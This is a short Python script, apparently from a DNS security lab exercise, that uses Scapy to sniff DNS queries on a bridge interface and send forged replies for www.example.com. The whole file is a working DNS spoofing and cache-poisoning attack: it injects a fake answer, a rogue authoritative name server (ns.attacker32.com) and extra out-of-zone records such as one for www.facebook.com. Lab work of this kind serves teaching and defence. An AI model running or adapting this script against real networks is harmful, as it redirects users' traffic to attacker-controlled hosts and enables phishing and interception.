#!/usr/bin/env python3
from scapy.all import *

# Define target domain and fake information
TARGET_DOMAIN = "www.example.com"
FAKE_NS = "ns.attacker32.com"
FAKE_IP = "1.2.3.4"  # IP for ns.attacker32.com

# Function to spoof DNS response
def spoof_dns(pkt):
    if DNS in pkt and TARGET_DOMAIN in pkt[DNS].qd.qname.decode('utf-8'):
        print(pkt.sprintf("{DNS: %IP.src% --> %IP.dst%: %DNS.id%}"))

        # Create spoofed DNS response
        ip = IP(src=pkt[IP].dst, dst=pkt[IP].src)  # Swap src and dst IPs
        udp = UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport)  # Swap UDP ports

        # Answer Section (Fake answer for TARGET_DOMAIN)
        anssec = DNSRR(rrname=pkt[DNS].qd.qname, ttl=300, rdata=FAKE_IP)

        # Authority Section (Fake NS records)
        authsec1 = DNSRR(rrname="example.com", type=2, ttl=259200, rdata="ns.attacker32.com")
        authsec2 = DNSRR(rrname="example.com", type=2, ttl=259200, rdata="ns.example.com")

        # Additional Section (Fake A records)
        addsec1 = DNSRR(rrname="ns.attacker32.com", type=1, ttl=259200, rdata="1.2.3.4")
        addsec2 = DNSRR(rrname="ns.example.net", type=1, ttl=259200, rdata="5.6.7.8")
        addsec3 = DNSRR(rrname="www.facebook.com", type=1, ttl=259200, rdata="3.4.5.6")

        # Create full DNS response packet
        dns = DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd, an=anssec, ns=authsec1/authsec2, ar=addsec1/addsec2/addsec3)
        spoofpkt = ip / udp / dns  # Assemble packet

        # Send the spoofed packet
        send(spoofpkt, verbose=0)
        print(f"Sent spoofed DNS response for {TARGET_DOMAIN} with additional entries.")

# Sniff DNS packets and respond
myFilter = "udp port 53"  # Filter for DNS packets
pkt = sniff(iface="br-b7f314cda2c9", filter=myFilter, prn=spoof_dns)
